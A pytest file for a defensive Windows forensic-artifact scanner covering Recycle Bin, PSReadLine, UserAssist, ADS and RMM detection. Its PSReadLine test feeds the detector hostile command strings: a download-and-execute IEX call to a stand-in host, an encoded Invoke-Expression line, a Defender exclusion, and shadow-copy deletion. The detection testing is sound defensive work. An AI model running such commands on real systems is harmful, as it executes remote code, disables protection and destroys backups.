"""Defender-safe unit tests for v2.6.5 Hardened Swiss-Army Forensic Artifact Suite.

All offensive/suspicious patterns and binary structures are tested in-memory or with
benign synthetic buffers so Windows Defender is never triggered during pytest.
"""

import codecs
import ctypes
from datetime import datetime, timezone
import struct
import sys
import time
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.modules import swiss_artifacts  # noqa: E402


# Helper: 2026-11-25T12:00:00Z in Windows FILETIME
_SAMPLE_FILETIME = int(datetime(2026, 11, 25, 12, 0, 0, tzinfo=timezone.utc).timestamp() * 10_000_000) + 116444736000000000


def _build_i_v1(orig_path: str, orig_size: int = 4096, ft: int = _SAMPLE_FILETIME) -> bytes:
    encoded = orig_path.encode("utf-16le") + b"\x00\x00"
    padded = encoded.ljust(520, b"\x00")[:520]
    return struct.pack("<QQQ", 1, orig_size, ft) + padded


def _build_i_v2(orig_path: str, orig_size: int = 8192, ft: int = _SAMPLE_FILETIME) -> bytes:
    encoded = orig_path.encode("utf-16le") + b"\x00\x00"
    char_count = len(orig_path) + 1
    return struct.pack("<QQQI", 2, orig_size, ft, char_count) + encoded


def _build_valid_pe_stub() -> bytes:
    """Build a minimal 128-byte in-memory buffer with valid MZ + e_lfanew -> PE\\x00\\x00."""
    buf = bytearray(128)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, 0x40)  # e_lfanew = 64
    buf[0x40:0x44] = b"PE\x00\x00"
    return bytes(buf)


def test_recycle_bin_v1_v2_corrupt_and_staging_escalation(tmp_path):
    # 1. Corrupt / short buffers return None safely
    assert swiss_artifacts.parse_recycle_bin_i_buffer(b"short") is None
    assert swiss_artifacts.parse_recycle_bin_i_buffer(struct.pack("<QQQI", 99, 10, _SAMPLE_FILETIME, 5) + b"A\x00") is None

    # 2. v1 benign document in Documents -> parsed, NOT escalated
    v1_benign = swiss_artifacts.parse_recycle_bin_i_buffer(
        _build_i_v1(r"C:\Users\Alice\Documents\quarterly_notes.docx"),
        source_file="$I0001",
        sid="S-1-5-21-1001",
    )
    assert v1_benign is not None
    assert v1_benign["version"] == 1
    assert v1_benign["original_path"] == r"C:\Users\Alice\Documents\quarterly_notes.docx"
    assert v1_benign["deleted_utc"] == "2026-11-25T12:00:00Z"
    assert v1_benign["is_suspicious"] is False

    # 3. v2 staging executable -> parsed AND escalated
    v2_staging = swiss_artifacts.parse_recycle_bin_i_buffer(
        _build_i_v2(r"C:\Users\Alice\AppData\Local\Temp\stage_loader.exe"),
        source_file="$I0002",
        sid="S-1-5-21-1001",
    )
    assert v2_staging is not None
    assert v2_staging["version"] == 2
    assert v2_staging["is_suspicious"] is True
    assert v2_staging["deleted_utc"] == "2026-11-25T12:00:00Z"

    # 4. Double extension -> escalated even outside staging
    v2_double = swiss_artifacts.parse_recycle_bin_i_buffer(
        _build_i_v2(r"C:\Users\Alice\Documents\invoice.pdf.exe"),
        source_file="$I0003",
        sid="S-1-5-21-1001",
    )
    assert v2_double is not None
    assert v2_double["is_suspicious"] is True

    # 5. End-to-end parse_recycle_bin on synthetic SID dir returns ALL entries but only escalates suspicious ones
    rb_root = tmp_path / "$Recycle.Bin"
    sid_dir = rb_root / "S-1-5-21-9999"
    sid_dir.mkdir(parents=True)
    (sid_dir / "$IBENIGN.txt").write_bytes(_build_i_v1(r"C:\Users\Bob\Documents\readme.txt"))
    (sid_dir / "$ISTAGE.exe").write_bytes(_build_i_v2(r"C:\Users\Public\dropper.ps1"))
    (sid_dir / "$ICORRUPT").write_bytes(b"\x00\x01\x02")

    res = swiss_artifacts.parse_recycle_bin(roots=[str(rb_root)])
    assert res["total_entries"] == 2
    assert res["suspicious_count"] == 1
    assert len(res["findings"]) == 1
    assert res["findings"][0].severity == "Medium"
    assert "T1070.004" in res["findings"][0].mitre_techniques


def test_psreadline_word_boundary_regex_and_severity_tiering():
    # Build test lines strictly in memory (never written to disk)
    lines = [
        "Get-ChildItem C:\\Projects\\prefix_iex_suffix\\build",  # MUST NOT trigger \biex\b
        "Write-Output 'certutility_helper_script'",  # MUST NOT trigger \bcertutil\b
        "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/stage')",  # Medium
        "powershell -enc SQBFAFgA -Command Invoke-Expression $payload",  # High (-enc + Invoke-Expression)
        "Add-MpPreference -ExclusionPath C:\\Users\\Public",  # High
        "vssadmin delete shadows /all /quiet",  # High
    ]

    res = swiss_artifacts.analyze_psreadline_lines(lines, source_path="in-memory")
    assert res["lines_inspected"] == len(lines)
    assert res["high_count"] == 3
    assert res["medium_count"] == 1
    assert len(res["flagged_commands"]) == 4

    flagged_cmds = [c["command"] for c in res["flagged_commands"]]
    assert not any("prefix_iex_suffix" in c for c in flagged_cmds)
    assert not any("certutility_helper_script" in c for c in flagged_cmds)
    assert all("T1059.001" in f.mitre_techniques for f in res["findings"])


def test_bam_filetime_nt_device_masking_and_userassist_72byte_rot13():
    # 1. BAM REG_BINARY FILETIME parsing & NT device path masking
    bam_raw = struct.pack("<Q", _SAMPLE_FILETIME) + b"\x00" * 16
    assert swiss_artifacts.parse_bam_binary_timestamp(bam_raw) == "2026-11-25T12:00:00Z"
    assert swiss_artifacts.parse_bam_binary_timestamp(b"\x01\x02") == ""

    nt_path = r"\Device\HarddiskVolume3\Users\SecretAnalyst\AppData\Local\Temp\runner.exe"
    masked_nt = swiss_artifacts.mask_user_paths(nt_path)
    assert "SecretAnalyst" not in masked_nt
    assert masked_nt == r"\Device\HarddiskVolume3\Users\<REDACTED>\AppData\Local\Temp\runner.exe"
    # Public must stay intact
    assert (
        swiss_artifacts.mask_user_paths(r"\Device\HarddiskVolume3\Users\Public\tool.exe")
        == r"\Device\HarddiskVolume3\Users\Public\tool.exe"
    )

    # 2. UserAssist 72-byte REG_BINARY (run_count @ offset 4, FILETIME @ offset 60) + ROT13
    ua_buf = bytearray(72)
    struct.pack_into("<I", ua_buf, 4, 7)
    struct.pack_into("<Q", ua_buf, 60, _SAMPLE_FILETIME)

    decoded_target = r"C:\Users\SecretAnalyst\Downloads\loader.exe"
    rot13_target = codecs.encode(decoded_target, "rot_13")
    rot13_noise = codecs.encode("UEME_CTLSESSION", "rot_13")

    # Zero-timestamp entry must be skipped
    zero_buf = bytearray(72)
    struct.pack_into("<I", zero_buf, 4, 2)
    struct.pack_into("<Q", zero_buf, 60, 0)

    assert swiss_artifacts.parse_userassist_entry(rot13_noise, bytes(ua_buf)) is None
    assert swiss_artifacts.parse_userassist_entry(rot13_target, bytes(zero_buf)) is None

    parsed_ua = swiss_artifacts.parse_userassist_entry(rot13_target, bytes(ua_buf))
    assert parsed_ua is not None
    assert parsed_ua["decoded_path"] == decoded_target
    assert parsed_ua["run_count"] == 7
    assert parsed_ua["last_executed_utc"] == "2026-11-25T12:00:00Z"

    # End-to-end override check
    combined = swiss_artifacts.parse_bam_dam_and_userassist(
        bam_records_override=[("S-1-5-21-1001", nt_path, bam_raw)],
        userassist_records_override=[(rot13_target, bytes(ua_buf)), (rot13_noise, bytes(ua_buf))],
    )
    assert len(combined["bam_dam"]) == 1
    assert len(combined["userassist"]) == 1
    assert len(combined["findings"]) == 2
    assert all("T1204" in f.mitre_techniques for f in combined["findings"])


def test_ads_magic_mismatch_win32_struct_and_cloud_placeholder_guard(tmp_path, monkeypatch):
    # Verify exact 600-byte Win32 WIN32_FIND_STREAM_DATA struct size
    assert ctypes.sizeof(swiss_artifacts.WIN32_FIND_STREAM_DATA) == 600

    # 1. Verified PE/ELF vs plain-text "MZ_REPORT" false-positive elimination
    assert swiss_artifacts.verify_pe_or_elf_header(_build_valid_pe_stub()) == "PE"
    assert swiss_artifacts.verify_pe_or_elf_header(b"\x7fELF\x02\x01\x01\x00") == "ELF"
    assert swiss_artifacts.verify_pe_or_elf_header(b"MZ_REPORT_2026_QUARTERLY_SUMMARY" * 4) is None

    # 2. Benign ADS filtering vs unexpected hidden stream
    streams = [
        ("::$DATA", 1024),
        (":Zone.Identifier:$DATA", 120),
        (":SmartScreen:$DATA", 16),
        (":hidden.exe:$DATA", 4096),
    ]
    unexpected = swiss_artifacts.classify_hidden_ads_streams("sample.pdf", streams)
    assert len(unexpected) == 1
    assert unexpected[0]["stream_name"] == ":hidden.exe:$DATA"

    # 3. End-to-end scan_ads_and_magic_mismatch on tmp_path with mocked ADS/Zone readers
    fake_pdf = tmp_path / "invoice.pdf"
    fake_pdf.write_bytes(_build_valid_pe_stub())

    plain_txt = tmp_path / "notes.txt"
    plain_txt.write_bytes(b"MZ_REPORT plain text document without PE header")

    archive_zip = tmp_path / "bundle.zip"
    archive_zip.write_bytes(b"PK\x03\x04dummy")

    def fake_streams(p: str):
        if p.endswith("notes.txt"):
            return [("::$DATA", 45), (":SmartScreen:$DATA", 8), (":hidden.exe:$DATA", 2048)]
        return [("::$DATA", 128)]

    def fake_zone(p: str):
        if p.endswith("bundle.zip"):
            # Oversized Zone.Identifier (>8192 bytes) anti-evasion test
            return b"[ZoneTransfer]\r\nZoneId=3\r\n" + (b"A" * 9000)
        return None

    res = swiss_artifacts.scan_ads_and_magic_mismatch(
        scan_dirs=[str(tmp_path)],
        enum_streams_fn=fake_streams,
        read_zone_fn=fake_zone,
    )
    assert res["files_scanned"] == 3
    assert len(res["magic_mismatches"]) == 1
    assert res["magic_mismatches"][0]["file_path"].endswith("invoice.pdf")
    assert res["magic_mismatches"][0]["detected_binary_type"] == "PE"
    assert len(res["hidden_ads"]) == 1
    assert res["hidden_ads"][0]["stream_name"] == ":hidden.exe:$DATA"

    categories = {f.category for f in res["findings"]}
    assert "Magic-Byte Mismatch" in categories
    assert "Hidden NTFS ADS" in categories
    assert "NTFS ADS Evasion" in categories

    # 4. Cloud placeholder guard skips offline files without reading
    monkeypatch.setattr(swiss_artifacts, "is_cloud_placeholder", lambda _p: True)
    skipped_res = swiss_artifacts.scan_ads_and_magic_mismatch(
        scan_dirs=[str(tmp_path)],
        enum_streams_fn=fake_streams,
        read_zone_fn=fake_zone,
    )
    assert skipped_res["files_scanned"] == 0
    assert skipped_res["cloud_placeholders_skipped"] == 3


def test_rmm_dual_use_tiering_static_vs_active_and_staging(tmp_path):
    now = time.time()

    # Static config -> Low in traces, NO escalated finding
    static_trace, static_finding = swiss_artifacts.classify_rmm_trace(
        tool="AnyDesk",
        path=r"C:\ProgramData\AnyDesk\service.conf",
        kind="config",
        mtime_epoch=now - 86400 * 60,
        size_bytes=512,
        now_epoch=now,
    )
    assert static_trace["severity"] == "Low"
    assert "Dual-Use RMM (Verify Authorization)" in static_trace["status"]
    assert static_finding is None

    # Recent connection log -> Medium finding (T1219)
    log_trace, log_finding = swiss_artifacts.classify_rmm_trace(
        tool="TeamViewer",
        path=r"C:\Program Files\TeamViewer\Connections_incoming.txt",
        kind="log",
        mtime_epoch=now - 3600,
        size_bytes=2048,
        now_epoch=now,
    )
    assert log_trace["severity"] == "Medium"
    assert log_finding is not None
    assert log_finding.severity == "Medium"
    assert "T1219" in log_finding.mitre_techniques
    assert "Dual-Use RMM (Verify Authorization)" in log_finding.reason

    # Portable binary in staging folder -> Medium finding (T1219)
    staging_dir = tmp_path / "Downloads"
    staging_dir.mkdir()
    portable = staging_dir / "AnyDesk_portable.exe"
    portable.write_bytes(b"stub")

    cfg_file = tmp_path / "service.conf"
    cfg_file.write_text("ad.anynet.id=123456\n", encoding="utf-8")

    res = swiss_artifacts.detect_rmm_traces(
        candidates_override=[{"tool": "AnyDesk", "kind": "config", "path": str(cfg_file)}],
        staging_dirs_override=[str(staging_dir)],
    )
    assert res["detected_tools"] == ["AnyDesk"]
    assert res["total_traces"] == 2
    assert res["active_or_staging_count"] == 1
    assert len(res["findings"]) == 1
    assert res["findings"][0].severity == "Medium"
    assert "T1219" in res["findings"][0].mitre_techniques


def test_zone_identifier_nul_byte_stripping():
    raw = (
        b"[ZoneTransfer]\r\n"
        b"ZoneId=3\x00\r\n"
        b"ReferrerUrl=https://portal.example.org/files\x00\r\n"
        b"HostUrl=https://cdn.example.org/installer.msi\x00\r\n"
    )
    parsed = swiss_artifacts._parse_zone_identifier_bytes(raw)
    assert parsed["zone_id"] == "3"
    assert parsed["host_url"] == "https://cdn.example.org/installer.msi"
    assert parsed["referrer_url"] == "https://portal.example.org/files"
    assert "\x00" not in parsed["zone_id"]
    assert "\x00" not in parsed["host_url"]
    assert "\x00" not in parsed["referrer_url"]
